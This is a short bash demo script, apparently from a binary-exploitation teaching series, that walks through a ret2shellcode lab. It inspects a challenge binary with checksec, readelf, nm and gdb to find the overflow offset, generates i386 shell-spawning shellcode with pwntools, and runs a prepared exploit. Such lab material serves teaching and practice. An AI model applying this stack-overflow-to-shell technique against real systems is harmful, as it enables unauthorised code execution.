#!/usr/bin/env bash
source "$(dirname "${BASH_SOURCE[0]}")/common.sh"

DIR="$CH/basic/ret2shellcode"
cd "$DIR"
BIN="./ret2shellcode"

_title "2. ret2shellcode：把 shellcode 写入可执行的 buf2"

_cmd "checksec --file=$BIN"
checksec --file="$BIN" 2>&1
_cmd "readelf -lW $BIN | grep -E 'LOAD|GNU_STACK'"
readelf -lW "$BIN" | grep -E 'LOAD|GNU_STACK'
_pause

_cmd "cat ret2shellcode.c"
cat ret2shellcode.c
_pause

_cmd "nm $BIN | grep buf2"
nm "$BIN" | grep buf2
_pause

_cmd "gdb：在 gets@plt 处下断点，计算偏移"
/usr/bin/gdb -nx -q -batch "$BIN" \
  -ex 'set pagination off' \
  -ex "b 'gets@plt'" \
  -ex 'run' \
  -ex 'p/x $ebp' \
  -ex 'p/x *(unsigned int*)($esp+4)' \
  -ex 'p/x $ebp - *(unsigned int*)($esp+4)' 2>&1
_pause

_cmd "生成 i386 shellcode"
python - <<'PY'
from pwn import *

context.arch = 'i386'
shellcode = asm(shellcraft.sh())
print("length =", len(shellcode))
print("has newline =", b'\n' in shellcode)
print("has null =", b'\x00' in shellcode)
PY
_pause

_run_exp "$DIR" 1
_pause
